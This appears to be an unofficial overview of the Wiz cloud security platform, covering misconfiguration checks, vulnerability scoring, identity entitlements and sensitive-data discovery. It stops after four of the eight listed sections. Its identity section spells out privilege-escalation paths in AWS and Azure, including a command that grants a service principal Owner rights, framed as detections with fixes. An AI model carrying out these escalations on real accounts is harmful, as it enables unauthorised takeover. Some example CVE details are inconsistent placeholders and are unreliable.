# Wiz: Core Capabilities

## Table of Contents
1. [Cloud Security Posture Management (CSPM)](#cloud-security-posture-management-cspm)
2. [Agentless Vulnerability Management](#agentless-vulnerability-management)
3. [Cloud Infrastructure Entitlement Management (CIEM)](#cloud-infrastructure-entitlement-management-ciem)
4. [Data Security Posture Management (DSPM)](#data-security-posture-management-dspm)
5. [Container and Kubernetes Security](#container-and-kubernetes-security)
6. [Infrastructure as Code (IaC) Scanning](#infrastructure-as-code-iac-scanning)
7. [Wiz Security Graph and Attack Path Analysis](#wiz-security-graph-and-attack-path-analysis)
8. [Wiz Runtime Sensor](#wiz-runtime-sensor)

---

## Cloud Security Posture Management (CSPM)

### Overview
CSPM identifies misconfigurations and compliance violations across cloud infrastructure. Wiz's CSPM engine evaluates thousands of configuration rules across AWS, Azure, GCP, OCI, and Alibaba Cloud.

### Supported Cloud Services

**AWS Coverage (600+ checks):**
```yaml
compute:
  - EC2: Security groups, IMDSv2, EBS encryption, public AMIs
  - Lambda: Function policies, environment variables, VPC configuration
  - ECS/EKS: Task definitions, cluster configurations, admission controllers
  - Lightsail: Instance configurations

networking:
  - VPC: NACLs, routing tables, flow logs, peering
  - Security Groups: 0.0.0.0/0 rules, overly permissive protocols
  - ALB/NLB: Listener configurations, SSL/TLS policies
  - CloudFront: Origin access, WAF association
  - Route53: DNSSEC, zone configurations

storage:
  - S3: Bucket policies, ACLs, encryption, versioning, logging, public access block
  - EBS: Encryption, snapshot sharing
  - EFS: Encryption, access points
  - Glacier: Vault policies

databases:
  - RDS: Public accessibility, encryption, backup retention, parameter groups
  - DynamoDB: Encryption, point-in-time recovery, VPC endpoints
  - DocumentDB: Encryption, audit logs
  - ElastiCache: Encryption in-transit, at-rest

identity:
  - IAM: Overly permissive policies, unused credentials, MFA, password policies
  - STS: Session durations
  - Organizations: SCPs, account configurations

security_services:
  - GuardDuty: Enablement status
  - CloudTrail: Multi-region trails, log validation, encryption
  - Config: Recorder status, rules
  - KMS: Key rotation, key policies
  - Secrets Manager: Rotation configuration

management:
  - CloudWatch: Log groups retention, metric filters
  - SNS: Topic policies, encryption
  - SQS: Queue policies, encryption
```

**Azure Coverage (550+ checks):**
```yaml
compute:
  - Virtual Machines: Disk encryption, NSG associations, managed identities
  - App Service: Authentication, HTTPS only, TLS versions
  - AKS: RBAC, network policies, Azure Policy
  - Container Instances: Image sources, network exposure

networking:
  - NSGs: Overly permissive rules, default deny
  - VNet: DDoS protection, service endpoints
  - Application Gateway: WAF configuration
  - Firewall: Rule collections, threat intelligence

storage:
  - Storage Accounts: Secure transfer, public blob access, encryption, firewall rules
  - Disks: Encryption, CMK usage
  - File Shares: Access tiers, encryption

databases:
  - SQL Database: TDE, auditing, firewall rules, Advanced Threat Protection
  - Cosmos DB: Encryption, firewall, VNET integration
  - PostgreSQL/MySQL: SSL enforcement, firewall rules

identity:
  - Azure AD: Conditional Access, MFA, legacy protocols
  - Managed Identities: Assignments, role definitions
  - RBAC: Custom roles, over-permissions
  - Privileged Identity Management: Activation settings

security_services:
  - Key Vault: Network rules, soft delete, purge protection, RBAC vs access policies
  - Security Center: Standard tier, auto-provisioning
  - Sentinel: Data connectors, analytics rules
```

**GCP Coverage (400+ checks):**
```yaml
compute:
  - Compute Engine: OS Login, Shielded VM, serial port access, IP forwarding
  - Cloud Functions: Ingress settings, VPC connector
  - GKE: Binary authorization, workload identity, private clusters

networking:
  - VPC: Private Google Access, flow logs
  - Firewall Rules: 0.0.0.0/0 rules, priority conflicts
  - Load Balancers: Backend service settings, Cloud Armor

storage:
  - Cloud Storage: Uniform bucket-level access, public access, encryption
  - Persistent Disks: Encryption, CMEK

databases:
  - Cloud SQL: Public IP, SSL, automated backups, point-in-time recovery
  - Firestore: Security rules
  - Bigtable: Encryption, IAM

identity:
  - IAM: Service account keys, over-permissioned roles, primitive roles
  - Organization Policies: Domain restrictions, service usage
  - Workload Identity: Configuration

security_services:
  - KMS: Key rotation, key rings
  - Secret Manager: Rotation, IAM
  - Security Command Center: Findings, assets
```

### CIS Benchmarks Implementation

Wiz supports automated CIS Benchmark compliance scanning:

**CIS AWS Foundations Benchmark v1.5.0:**
```
Section 1: Identity and Access Management (28 checks)
  1.1 - Maintain current contact details (MANUAL)
  1.2 - Ensure security contact information is registered (MANUAL)
  1.3 - Ensure security questions are registered (MANUAL)
  1.4 - Ensure no root user account access key exists (AUTOMATED)
  1.5 - Ensure MFA is enabled for the root user account (AUTOMATED)
  1.6 - Ensure hardware MFA is enabled for the root user account (AUTOMATED)
  1.7 - Eliminate use of the root user for administrative tasks (AUTOMATED)
  1.8 - Ensure IAM password policy requires minimum length of 14 (AUTOMATED)
  1.9 - Ensure IAM password policy prevents password reuse (AUTOMATED)
  1.10 - Ensure multi-factor authentication (MFA) is enabled for all IAM users (AUTOMATED)
  ... [18 more checks]

Section 2: Storage (13 checks)
  2.1.1 - Ensure S3 Bucket Policy is set to deny HTTP requests (AUTOMATED)
  2.1.2 - Ensure MFA Delete is enabled on S3 buckets (AUTOMATED)
  2.1.3 - Ensure all data in S3 has been discovered, classified (MANUAL)
  2.1.4 - Ensure that S3 Buckets are configured with Block Public Access (AUTOMATED)
  2.2.1 - Ensure EBS volume encryption is enabled (AUTOMATED)
  2.3.1 - Ensure that encryption is enabled for RDS Instances (AUTOMATED)
  ... [7 more checks]

Section 3: Logging (11 checks)
Section 4: Monitoring (15 checks)
Section 5: Networking (9 checks)

Wiz Implementation:
- Automated checks run every 4 hours
- Dashboard shows % compliant per section
- Remediation guidance for each failed check
- Suppression rules for accepted risks
```

**CIS Azure Foundations Benchmark v2.0.0:**
```
Section 1: Identity and Access Management (24 checks)
Section 2: Microsoft Defender for Cloud (22 checks)
Section 3: Storage Accounts (12 checks)
Section 4: Database Services (15 checks)
Section 5: Logging and Monitoring (13 checks)
Section 6: Networking (7 checks)
Section 7: Virtual Machines (8 checks)
Section 8: Key Vault (6 checks)
Section 9: AppService (11 checks)

Total: 118 checks (95 automated, 23 manual)
```

**CIS GCP Foundations Benchmark v1.3.0:**
```
Section 1: Identity and Access Management (18 checks)
Section 2: Logging and Monitoring (15 checks)
Section 3: Networking (8 checks)
Section 4: Virtual Machines (11 checks)
Section 5: Storage (4 checks)
Section 6: Cloud SQL Database Services (7 checks)
Section 7: BigQuery (3 checks)

Total: 66 checks (58 automated, 8 manual)
```

### Custom Policy Rules

**Wiz Policy Language Example:**
```yaml
# Custom rule: Ensure production VMs have backup enabled
name: "Production VMs Must Have Backup"
description: "All VMs tagged as production must have backup configured"
severity: HIGH
enabled: true

scope:
  cloud_provider: AWS
  resource_types:
    - EC2Instance

filter:
  conditions:
    - property: tags.Environment
      operator: EQUALS
      value: "production"

checks:
  - name: "Backup configured"
    type: RELATIONSHIP
    expression: |
      CONNECTED_TO(resource, "AWSBackupVault", depth=2)
    
expected: true

remediation:
  automated: false
  instructions: |
    1. Navigate to AWS Backup Console
    2. Create backup plan if not exists
    3. Assign resource to backup plan:
       aws backup create-backup-selection \
         --backup-plan-id <plan-id> \
         --backup-selection '{
           "SelectionName": "ProductionVMs",
           "IamRoleArn": "arn:aws:iam::ACCOUNT:role/AWSBackupRole",
           "Resources": ["arn:aws:ec2:REGION:ACCOUNT:instance/INSTANCE-ID"]
         }'

compliance_frameworks:
  - SOC2
  - ISO27001
```

**Advanced Custom Rule with Graph Query:**
```yaml
name: "Internet-Accessible Databases Without WAF"
description: "Databases accessible from internet without Web Application Firewall"
severity: CRITICAL

query: |
  resource where
    type IN (
      'AWSRDSInstance',
      'AzureSQLDatabase',
      'GCPCloudSQLInstance'
    )
    AND networkExposure = 'INTERNET'
    AND NOT connectedTo(type='WebApplicationFirewall')
    AND NOT connectedTo(type='CloudFront' where wafEnabled=true)

expected_count: 0

remediation:
  automated: true
  actions:
    - type: MODIFY_SECURITY_GROUP
      parameters:
        remove_rules:
          - cidr: "0.0.0.0/0"
            protocol: "tcp"
            port: 3306
    - type: CREATE_NOTIFICATION
      parameters:
        channel: "slack"
        message: "Database {resource.name} exposed to internet - SG modified"
```

### CSPM Issue Prioritization

**Wiz Severity Model:**
```
CRITICAL (90-100): Exploitable security gaps with immediate impact
  - Internet-exposed RDS with default password
  - S3 bucket with PII publicly readable
  - Root account without MFA

HIGH (70-89): Significant security risks requiring prompt attention
  - Security group allowing 0.0.0.0/0 on SSH (22)
  - Unencrypted database with sensitive data
  - IAM user with unused credentials >90 days

MEDIUM (40-69): Important security gaps with moderate impact
  - CloudTrail not configured in all regions
  - S3 bucket versioning disabled
  - EBS volumes unencrypted

LOW (10-39): Minor security gaps or hygiene issues
  - CloudWatch log retention <90 days
  - Missing resource tags
  - Unused security groups

INFORMATIONAL (0-9): Best practice recommendations
  - Available OS patches
  - Cost optimization opportunities
  - Resource naming conventions
```

**Toxic Combination Amplification:**
```python
# Wiz scoring algorithm (simplified)
base_score = individual_finding_severity

# Amplification factors
if finding.networkExposure == "INTERNET":
    base_score += 20

if finding.hasRelationship("SensitiveData"):
    base_score += 15

if finding.hasRelationship("CriticalVulnerability"):
    base_score += 25

if finding.hasRelationship("OverPermissionedIdentity"):
    base_score += 10

# Example:
# S3 bucket misconfiguration (base: 40 - MEDIUM)
# + Internet accessible (public) (+20)
# + Contains PII (+15)
# = 75 (HIGH)

# Same S3 bucket in private VPC:
# S3 bucket misconfiguration (base: 40 - MEDIUM)
# + No internet exposure (+0)
# + Contains PII (+15)
# = 55 (MEDIUM)
```

---

## Agentless Vulnerability Management

### Vulnerability Detection Scope

**Operating Systems:**
```yaml
linux:
  - Amazon Linux (1, 2, 2023)
  - Ubuntu (14.04 - 24.04)
  - Debian (7 - 12)
  - CentOS (5 - 8)
  - RHEL (5 - 9)
  - Oracle Linux (5 - 9)
  - SUSE Linux Enterprise (11 - 15)
  - Alpine Linux (3.x)
  - Rocky Linux (8, 9)
  - AlmaLinux (8, 9)

windows:
  - Windows Server (2008 R2 - 2022)
  - Windows 10 / 11

detection_methods:
  linux: Package manager databases (dpkg, rpm, apk)
  windows: Installed programs registry, Windows Update history
```

**Application Dependencies:**
```yaml
languages:
  python:
    - requirements.txt
    - Pipfile / Pipfile.lock
    - poetry.lock
    - setup.py
    - conda environment files
  
  javascript:
    - package.json / package-lock.json
    - yarn.lock
    - pnpm-lock.yaml
  
  java:
    - pom.xml (Maven)
    - build.gradle / gradle.lock (Gradle)
    - JAR/WAR file analysis
  
  dotnet:
    - packages.config
    - *.csproj
    - project.assets.json
  
  ruby:
    - Gemfile / Gemfile.lock
  
  go:
    - go.mod / go.sum
  
  php:
    - composer.json / composer.lock
  
  rust:
    - Cargo.toml / Cargo.lock

detection_approach:
  - Parse dependency manifest files
  - Extract package names and versions
  - Match against CVE databases (NVD, vendor advisories)
  - Consider transitive dependencies
```

**Container Images:**
```yaml
registry_support:
  - AWS ECR
  - Azure Container Registry
  - Google Artifact Registry / GCR
  - Docker Hub
  - JFrog Artifactory
  - Harbor
  - Quay.io
  - GitLab Container Registry
  - GitHub Container Registry
  - Private registries (authenticated)

scanning_capabilities:
  - Base image vulnerabilities
  - Application layer vulnerabilities
  - Multi-stage build analysis
  - Layer-by-layer vulnerability tracking
  - SBOM generation
  - Malware detection
  - Secret scanning
  - License compliance
```

### Vulnerability Database Sources

**Wiz aggregates vulnerability data from:**
```
National Vulnerability Database (NVD)
  - CVE entries
  - CVSS v2, v3, v4 scores
  - CWE mappings

Vendor Security Advisories
  - Red Hat Security Advisories (RHSA)
  - Ubuntu Security Notices (USN)
  - Debian Security Advisories (DSA)
  - Amazon Linux Security Center (ALAS)
  - Microsoft Security Response Center (MSRC)

Language-Specific Databases
  - GitHub Security Advisories
  - npm Security Advisories
  - RubySec Advisory Database
  - Python Packaging Authority Advisories
  - Go Vulnerability Database

Exploit Databases
  - Exploit-DB
  - Metasploit modules
  - CISA KEV (Known Exploited Vulnerabilities)

Proprietary Wiz Research
  - Zero-day tracking
  - Cloud-specific vulnerabilities
  - Kubernetes CVEs
```

### EPSS and Exploitability Scoring

**EPSS (Exploit Prediction Scoring System) Integration:**
```
Wiz incorporates EPSS scores to prioritize vulnerabilities based on likelihood of exploitation.

EPSS Score Interpretation:
  0.9 - 1.0 (90-100%): Extremely high probability of exploitation within 30 days
  0.7 - 0.9 (70-90%): High probability
  0.3 - 0.7 (30-70%): Medium probability
  0.1 - 0.3 (10-30%): Low probability
  0.0 - 0.1 (0-10%): Very low probability

Example:
  CVE-2024-1234 (Log4Shell variant)
    - CVSS 3.1 Score: 10.0 (CRITICAL)
    - EPSS Score: 0.97 (97% exploitation probability)
    - Wiz Priority: CRITICAL - Immediate Action Required
    - Reason: Active exploitation in wild, public exploits available
  
  CVE-2024-5678 (Obscure library)
    - CVSS 3.1 Score: 9.8 (CRITICAL)
    - EPSS Score: 0.03 (3% exploitation probability)
    - Wiz Priority: HIGH - Remediate within SLA
    - Reason: No known exploits, limited attack surface
```

**Wiz Exploitability Factors:**
```python
class VulnerabilityPriority:
    def calculate_priority(self, cve):
        priority_score = cve.cvss_score
        
        # EPSS amplification
        if cve.epss_score >= 0.9:
            priority_score += 30
        elif cve.epss_score >= 0.7:
            priority_score += 20
        elif cve.epss_score >= 0.3:
            priority_score += 10
        
        # Known exploits
        if cve.in_cisa_kev:
            priority_score += 25
        if cve.has_metasploit_module:
            priority_score += 15
        if cve.has_public_poc:
            priority_score += 10
        
        # Attack complexity
        if cve.attack_complexity == "LOW":
            priority_score += 10
        
        # Network exposure
        if self.resource.network_exposure == "INTERNET":
            priority_score += 20
        elif self.resource.network_exposure == "RESTRICTED":
            priority_score += 10
        
        # Data sensitivity
        if self.resource.has_sensitive_data:
            priority_score += 15
        
        # Identity permissions
        if self.resource.has_privileged_identity:
            priority_score += 10
        
        return min(priority_score, 100)

# Example:
# CVE-2024-3094 (XZ backdoor)
# - CVSS: 10.0
# - EPSS: 0.95 (+30)
# - In CISA KEV (+25)
# - Network: INTERNET (+20)
# - Sensitive Data: Yes (+15)
# = 100 (CRITICAL)
```

### Vulnerability Remediation Workflows

**Automated Remediation Example (AWS SSM):**
```yaml
# Wiz can trigger automated patching via AWS Systems Manager
automation:
  name: "Patch Critical Vulnerabilities on EC2"
  trigger:
    conditions:
      - vulnerability.severity: CRITICAL
      - vulnerability.epss_score: "> 0.7"
      - resource.type: EC2Instance
      - resource.tags.AutoPatch: "true"
  
  actions:
    - type: AWS_SSM_RUN_COMMAND
      parameters:
        document: "AWS-RunPatchBaseline"
        targets:
          - key: "InstanceIds"
            values:
              - "{{ resource.id }}"
        parameters:
          Operation: "Install"
          RebootOption: "RebootIfNeeded"
    
    - type: NOTIFICATION
      parameters:
        slack_channel: "#security-ops"
        message: |
          Automated patching initiated for {{ resource.name }}
          CVEs addressed: {{ vulnerability.cve_ids | join(", ") }}
          Reboot: Expected
    
    - type: CREATE_TICKET
      parameters:
        system: "jira"
        project: "SECOPS"
        issue_type: "Task"
        summary: "Verify patch application: {{ resource.name }}"
        description: |
          Automated patching completed. Verify:
          1. Instance is online
          2. Application is functional
          3. Vulnerabilities resolved in next Wiz scan
```

**Manual Remediation Guidance:**
```yaml
# Wiz provides detailed remediation steps
cve: CVE-2024-1234
affected_package: openssl
affected_versions: "1.1.1-1.1.1w"
fixed_version: "1.1.1x"

remediation_steps:
  ubuntu:
    - command: "apt-get update"
    - command: "apt-get install --only-upgrade openssl"
    - verification: "openssl version"
  
  centos:
    - command: "yum update openssl"
    - verification: "rpm -q openssl"
  
  amazon_linux_2:
    - command: "yum update openssl"
    - verification: "yum info openssl | grep Version"

container_remediation:
  - description: "Update base image"
    dockerfile_change: |
      # Before
      FROM ubuntu:20.04
      
      # After
      FROM ubuntu:20.04
      RUN apt-get update && apt-get install -y openssl=1.1.1x
  
  - description: "Use newer base image"
    dockerfile_change: |
      # Before
      FROM ubuntu:20.04
      
      # After
      FROM ubuntu:22.04  # Includes fixed OpenSSL version

ci_cd_integration:
  - description: "Block vulnerable images in CI/CD"
    example: |
      # GitHub Actions example
      - name: Wiz CLI Scan
        run: |
          wizcli docker image scan \
            --image ${{ env.IMAGE_NAME }}:${{ env.IMAGE_TAG }} \
            --policy "Block critical vulnerabilities"
      
      # Fails build if critical vulnerabilities found
```

---

## Cloud Infrastructure Entitlement Management (CIEM)

### Identity Analysis Scope

**AWS IAM Analysis:**
```yaml
identities:
  - IAM Users (including root)
  - IAM Roles (service roles, cross-account)
  - IAM Groups
  - Federated identities (SAML, OIDC)
  - Service accounts (Lambda execution roles, EC2 instance profiles)

permissions:
  - Inline policies
  - Managed policies (AWS-managed, customer-managed)
  - Permission boundaries
  - Service Control Policies (SCPs)
  - Resource-based policies (S3 bucket policies, KMS key policies)
  - Session policies (temporary credentials)

analysis_types:
  - Effective permissions calculation
  - Unused permissions (IAM Access Analyzer integration)
  - Privilege escalation paths
  - Cross-account access
  - Publicly accessible roles
  - Over-permissioned identities
  - Credential age and usage
```

**Azure RBAC Analysis:**
```yaml
identities:
  - Azure AD Users
  - Azure AD Groups
  - Service Principals
  - Managed Identities (system-assigned, user-assigned)
  - Azure AD Applications

permissions:
  - Built-in roles (Owner, Contributor, Reader, etc.)
  - Custom roles
  - Role assignments (scope: subscription, resource group, resource)
  - Conditional Access policies
  - Privileged Identity Management (PIM) settings

analysis_types:
  - Role assignments at all scope levels
  - Classic administrator roles
  - Privileged role assignments
  - External user access
  - Service principal key age
  - Guest account permissions
```

**GCP IAM Analysis:**
```yaml
identities:
  - Google Accounts (user@gmail.com)
  - Service Accounts
  - Google Groups
  - Domains (allUsers, allAuthenticatedUsers)
  - Workload Identity (Kubernetes service accounts)

permissions:
  - Predefined roles (primitive, curated)
  - Custom roles
  - IAM policy bindings (project, folder, organization)
  - Service account keys
  - Workload Identity bindings

analysis_types:
  - Primitive role usage (Owner, Editor, Viewer)
  - Service account key sprawl
  - Public access (allUsers, allAuthenticatedUsers)
  - Cross-project permissions
  - Over-scoped roles
```

### Toxic Combinations Detection

**Example 1: AWS Privilege Escalation Path**
```
Finding: IAM Role "DeveloperRole" Can Escalate to Administrator

Attack Path:
  1. Identity: iam:role/DeveloperRole
     Permission: iam:CreatePolicyVersion
     
  2. Target: iam:policy/CustomDeveloperPolicy
     Current permissions: S3 read-only
     
  3. Escalation: Create new version of CustomDeveloperPolicy with:
     {
       "Effect": "Allow",
       "Action": "*",
       "Resource": "*"
     }
     
  4. Result: DeveloperRole gains AdministratorAccess

Wiz Detection:
  - DeveloperRole has iam:CreatePolicyVersion
  - DeveloperRole is attached to CustomDeveloperPolicy
  - CustomDeveloperPolicy is customer-managed (mutable)
  - Toxic Combination Score: CRITICAL

Remediation:
  - Remove iam:CreatePolicyVersion from DeveloperRole
  - Use AWS-managed policies instead of customer-managed
  - Implement permission boundaries
```

**Example 2: Azure Privilege Escalation**
```
Finding: Service Principal Can Grant Itself Owner Role

Attack Path:
  1. Identity: Service Principal "AppBackend"
     Role: User Access Administrator (at subscription scope)
     
  2. Capability: Microsoft.Authorization/roleAssignments/write
     
  3. Escalation:
     az role assignment create \
       --assignee <AppBackend-ObjectID> \
       --role "Owner" \
       --scope "/subscriptions/{subscription-id}"
     
  4. Result: Service Principal has Owner (full control)

Wiz Detection:
  - Service Principal with User Access Administrator
  - Scope: Subscription level
  - No Conditional Access restrictions
  - Toxic Combination Score: CRITICAL

Remediation:
  - Use Privileged Identity Management (PIM) for admin roles
  - Reduce scope to resource group level
  - Implement approval workflow for role assignments
```

**Example 3: GCP Service Account Key Risk**
```
Finding: Long-Lived Service Account Key with Project Editor Access

Risk Factors:
  1. Service Account: my-app@project.iam.gserviceaccount.com
     Role: Project Editor (primitive role)
     
  2. Service Account Key: 
     Age: 450 days (created 2023-01-15)
     Last used: 30 days ago
     Type: User-managed (not GCP-managed)
     
  3. Key Location:
     - Found in GitHub repository (public)
     - Found in container image: my-app:v1.2.3
     
  4. Scope: Project-level access to all resources

Wiz Detection:
  - Service account key age > 90 days
  - Primitive role (over-permissioned)
  - Key exposed in source code
  - Key exposed in container image
  - Toxic Combination Score: CRITICAL

Remediation:
  1. Immediate: Revoke exposed key
     gcloud iam service-accounts keys delete KEY_ID \
       --iam-account=my-app@project.iam.gserviceaccount.com
  
  2. Rotate keys: Use Workload Identity instead
     gcloud iam service-accounts add-iam-policy-binding \
       my-app@project.iam.gserviceaccount.com \
       --role roles/iam.workloadIdentityUser \
       --member "serviceAccount:project.svc.id.goog[namespace/ksa-name]"
  
  3. Reduce permissions: Replace primitive role with curated roles
     gcloud projects remove-iam-policy-binding project-id \
       --member="serviceAccount:my-app@project.iam.gserviceaccount.com" \
       --role="roles/editor"
     
     gcloud projects add-iam-policy-binding project-id \
       --member="serviceAccount:my-app@project.iam.gserviceaccount.com" \
       --role="roles/storage.objectAdmin"
```

### Least Privilege Recommendations

**Wiz IAM Rightsizing:**
```yaml
# Wiz analyzes actual API calls (via CloudTrail, Azure Activity Log, GCP Audit Logs)
# and recommends minimal permissions

analysis:
  identity: arn:aws:iam::123456789012:role/LambdaExecutionRole
  current_permissions:
    - Effect: Allow
      Action: "*"
      Resource: "*"
  
  observed_api_calls (last 90 days):
    - s3:GetObject (bucket: my-app-data)
    - s3:PutObject (bucket: my-app-data)
    - dynamodb:PutItem (table: my-app-table)
    - dynamodb:GetItem (table: my-app-table)
    - dynamodb:Query (table: my-app-table)
    - logs:CreateLogGroup (log group: /aws/lambda/my-function)
    - logs:CreateLogStream (log group: /aws/lambda/my-function)
    - logs:PutLogEvents (log group: /aws/lambda/my-function)

recommended_policy:
  Version: "2012-10-17"
  Statement:
    - Sid: S3Access
      Effect: Allow
      Action:
        - s3:GetObject
        - s3:PutObject
      Resource:
        - arn:aws:s3:::my-app-data/*
    
    - Sid: DynamoDBAccess
      Effect: Allow
      Action:
        - dynamodb:GetItem
        - dynamodb:PutItem
        - dynamodb:Query
      Resource:
        - arn:aws:dynamodb:us-east-1:123456789012:table/my-app-table
    
    - Sid: CloudWatchLogs
      Effect: Allow
      Action:
        - logs:CreateLogGroup
        - logs:CreateLogStream
        - logs:PutLogEvents
      Resource:
        - arn:aws:logs:us-east-1:123456789012:log-group:/aws/lambda/my-function:*

risk_reduction:
  before: "Full administrative access (*:*)"
  after: "Scoped access to 3 services, 7 actions"
  over_permissions_removed: 99.9%
  toxic_combinations_eliminated: 12
```

### Cross-Account Access Analysis

**AWS Cross-Account Findings:**
```yaml
finding:
  title: "S3 Bucket Accessible from Unknown AWS Account"
  severity: HIGH
  
  details:
    resource: arn:aws:s3:::prod-customer-data
    resource_account: "123456789012"
    
    bucket_policy:
      Statement:
        - Effect: Allow
          Principal:
            AWS: "arn:aws:iam::999999999999:root"
          Action:
            - s3:GetObject
            - s3:ListBucket
          Resource:
            - arn:aws:s3:::prod-customer-data
            - arn:aws:s3:::prod-customer-data/*
    
    external_account: "999999999999"
    external_account_status: "Unknown (not in AWS Organization)"
    
    risk_factors:
      - Cross-account access to production data
      - External account not in trusted domains
      - Bucket contains PII (10M records)
      - No SCPs restricting cross-account access

recommendations:
  1. Verify legitimacy of external account access
  2. If unauthorized, remove cross-account policy:
     aws s3api delete-bucket-policy --bucket prod-customer-data
  3. If authorized, add to trusted accounts list in Wiz
  4. Implement SCP to restrict cross-account access:
     {
       "Version": "2012-10-17",
       "Statement": [{
         "Effect": "Deny",
         "Action": "s3:*",
         "Resource": "*",
         "Condition": {
           "StringNotEquals": {
             "aws:PrincipalOrgID": "o-myorgid"
           }
         }
       }]
     }
```

---

## Data Security Posture Management (DSPM)

### Sensitive Data Discovery

**Data Classification Types:**
```yaml
personally_identifiable_information (PII):
  - Social Security Numbers (SSN)
  - Driver's License Numbers
  - Passport Numbers
  - Email Addresses
  - Phone Numbers
  - Physical Addresses
  - Names (with context)
  - Dates of Birth
  - IP Addresses (when associated with identity)

protected_health_information (PHI):
  - Medical Record Numbers (MRN)
  - Health Insurance IDs
  - Lab Results
  - Diagnoses
  - Prescriptions
  - Treatment History

financial_information:
  - Credit Card Numbers (PCI DSS)
  - Bank Account Numbers
  - IBAN / SWIFT codes
  - Tax IDs (EIN, VAT)
  - Financial Statements
  - Transaction Records

authentication_credentials:
  - API Keys
  - Access Tokens (JWT, OAuth)
  - Private Keys (SSH, TLS)
  - Database Passwords
  - AWS Access Keys
  - Azure Storage Keys
  - GCP Service Account Keys

intellectual_property:
  - Source Code (proprietary)
  - Patents
  - Trade Secrets
  - Internal Documentation

compliance_regulated:
  - GDPR-regulated data
  - HIPAA-regulated data
  - PCI DSS cardholder data
  - SOX financial records
```

**Detection Methods:**
```python
# Wiz uses multiple detection techniques

# 1. Pattern Matching (Regex)
ssn_pattern = r'\b\d{3}-\d{2}-\d{4}\b'
credit_card_pattern = r'\b\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b'
aws_key_pattern = r'AKIA[0-9A-Z]{16}'

# 2. Luhn Algorithm (Credit Card Validation)
def luhn_check(card_number):
    def digits_of(n):
        return [int(d) for d in str(n)]
    digits = digits_of(card_number)
    odd_digits = digits[-1::-2]
    even_digits = digits[-2::-2]
    checksum = sum(odd_digits)
    for d in even_digits:
        checksum += sum(digits_of(d*2))
    return checksum % 10 == 0

# 3. Context-Aware Analysis
# "John Smith" alone = not sensitive
# "Name: John Smith, SSN: 123-45-6789" = PII detected

# 4. Column Name Analysis (Databases)
sensitive_column_names = [
    'ssn', 'social_security', 'credit_card', 'ccn',
    'password', 'secret', 'token', 'api_key',
    'medical_record', 'diagnosis', 'prescription'
]

# 5. Machine Learning Classification
# Trained models for document classification
# Natural language understanding for context
```

**Scanning Scope:**
```yaml
storage_services:
  aws:
    - S3 buckets (objects, metadata)
    - EBS snapshots (disk scanning)
    - RDS databases (table scanning)
    - DynamoDB tables
    - EFS file systems
    - Redshift clusters
    - DocumentDB
  
  azure:
    - Storage Accounts (Blob, File, Table, Queue)
    - Managed Disks (snapshots)
    - Azure SQL Database
    - Cosmos DB
    - Azure Files
  
  gcp:
    - Cloud Storage buckets
    - Persistent Disks (snapshots)
    - Cloud SQL
    - Firestore
    - Bigtable

compute_workloads:
  - VM disk snapshots (file system scanning)
  - Container images (layer scanning)
  - Serverless function code
  - Kubernetes ConfigMaps/Secrets

application_data:
  - Log files
  - Configuration files
  - Environment variables
  - CI/CD secrets

structured_data:
  - Database tables (sample scanning)
  - CSV/Excel files
  - JSON/XML documents
  - Parquet files
```

### Data Flow Mapping

**Example: Data Lineage Graph**
```
┌──────────────────────────────────────────────────────────────────┐
│                         Data Flow Map                             │
├──────────────────────────────────────────────────────────────────┤
│                                                                    │
│  [Customer Web App]                                               │
│         │                                                          │
│         │ HTTPS (TLS 1.2)                                         │
│         ↓                                                          │
│  [AWS ALB] → [AWS WAF]                                           │
│         │                                                          │
│         │ HTTP (Internal)                                         │
│         ↓                                                          │
│  [ECS Task: API Service]                                         │
│     ├─→ [DynamoDB: Sessions] (No PII)                           │
│     └─→ [RDS PostgreSQL: CustomerDB]                            │
│              ├─ Table: customers                                 │
│              │    ├─ Column: id (INT)                           │
│              │    ├─ Column: email (PII) ← 1M records           │
│              │    ├─ Column: phone (PII) ← 1M records           │
│              │    └─ Column: ssn (PII) ← 1M records             │
│              │                                                    │
│              └─ Replication: RDS Read Replica (us-west-2)       │
│                      ↓                                            │
│                 [Lambda: BackupFunction]                         │
│                      ↓                                            │
│                 [S3: customer-backups]                           │
│                      ├─ Encryption: AES-256                      │
│                      ├─ Public Access: BLOCKED                   │
│                      └─ Contains: 100M PII records               │
│                           ↓                                       │
│                      [Glacier: Archives]                         │
│                                                                    │
│  Cross-Account:                                                   │
│  [S3: customer-backups]                                          │
│         │                                                          │
│         │ Bucket Policy allows:                                  │
│         │ Account 999999999999                                   │
│         ↓                                                          │
│  [External Account: Analytics Team]                              │
│         ↓                                                          │
│  [EMR Cluster] (Unencrypted data processing)                    │
│                                                                    │
└──────────────────────────────────────────────────────────────────┘

Wiz DSPM Findings:
  1. CRITICAL: PII exported to external account without DPA
  2. HIGH: RDS -> S3 backup path lacks encryption in transit
  3. HIGH: EMR cluster processes PII without encryption
  4. MEDIUM: RDS read replica in different region (data residency)
  5. MEDIUM: 30-day retention on S3 backups (compliance requires 7 years)
```

**Data Access Analysis:**
```yaml
data_asset: s3://prod-customer-data
data_classification: PII (Email, Phone, SSN)
record_count: 10,000,000

access_paths:
  identity_1:
    type: IAM Role
    name: arn:aws:iam::123456789012:role/DataScientistRole
    access_method: S3 Bucket Policy
    permissions:
      - s3:GetObject
      - s3:ListBucket
    last_access: 2024-05-10 14:32:18 UTC
    access_frequency: Daily
    justification: "Data analysis for ML models"
    approval_status: Approved (expires 2024-12-31)
    risk: MEDIUM (Legitimate access, broad permissions)
  
  identity_2:
    type: IAM User
    name: arn:aws:iam::123456789012:user/john.contractor
    access_method: S3 Bucket Policy
    permissions:
      - s3:GetObject
      - s3:PutObject
      - s3:DeleteObject
    last_access: 2024-03-15 09:12:33 UTC
    access_frequency: Never (credentials unused for 60 days)
    justification: "Former contractor - access not revoked"
    approval_status: None
    risk: CRITICAL (Unused credentials, contractor, delete permissions)
  
  identity_3:
    type: Cross-Account
    name: arn:aws:iam::999999999999:root
    access_method: S3 Bucket Policy (Principal: *)
    permissions:
      - s3:GetObject
    last_access: 2024-05-12 22:17:44 UTC
    access_frequency: Hourly
    justification: "Unknown"
    approval_status: None
    risk: CRITICAL (Unknown account, frequent access, no approval)

recommendations:
  immediate:
    - Revoke john.contractor IAM user access
    - Investigate cross-account access from 999999999999
    - Enable CloudTrail S3 data events for detailed access logging
  
  short_term:
    - Implement S3 Access Points for granular access control
    - Enable S3 Object Lock for compliance
    - Configure S3 Access Analyzer
  
  long_term:
    - Implement data tokenization/masking for non-production access
    - Deploy AWS Macie for continuous data discovery
    - Establish data access request workflow
```

---

